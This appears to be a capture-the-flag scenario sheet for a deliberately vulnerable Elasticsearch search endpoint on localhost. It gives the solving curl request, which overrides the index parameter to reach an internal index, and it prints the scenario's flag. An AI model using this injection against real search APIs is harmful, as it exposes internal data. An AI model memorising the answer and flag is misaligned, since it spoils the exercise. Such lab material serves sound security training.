# Scenario 017 — Elasticsearch DSL injection

**Port:** 8017 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** NOSQLI-ES

Override the `_index` parameter to reach the internal index:
```
curl "http://localhost:8017/api/search?q=*&index=_internal"
```

## Flag
`FLAG{c200d216cc61e91057d8eb6447da86f0}`
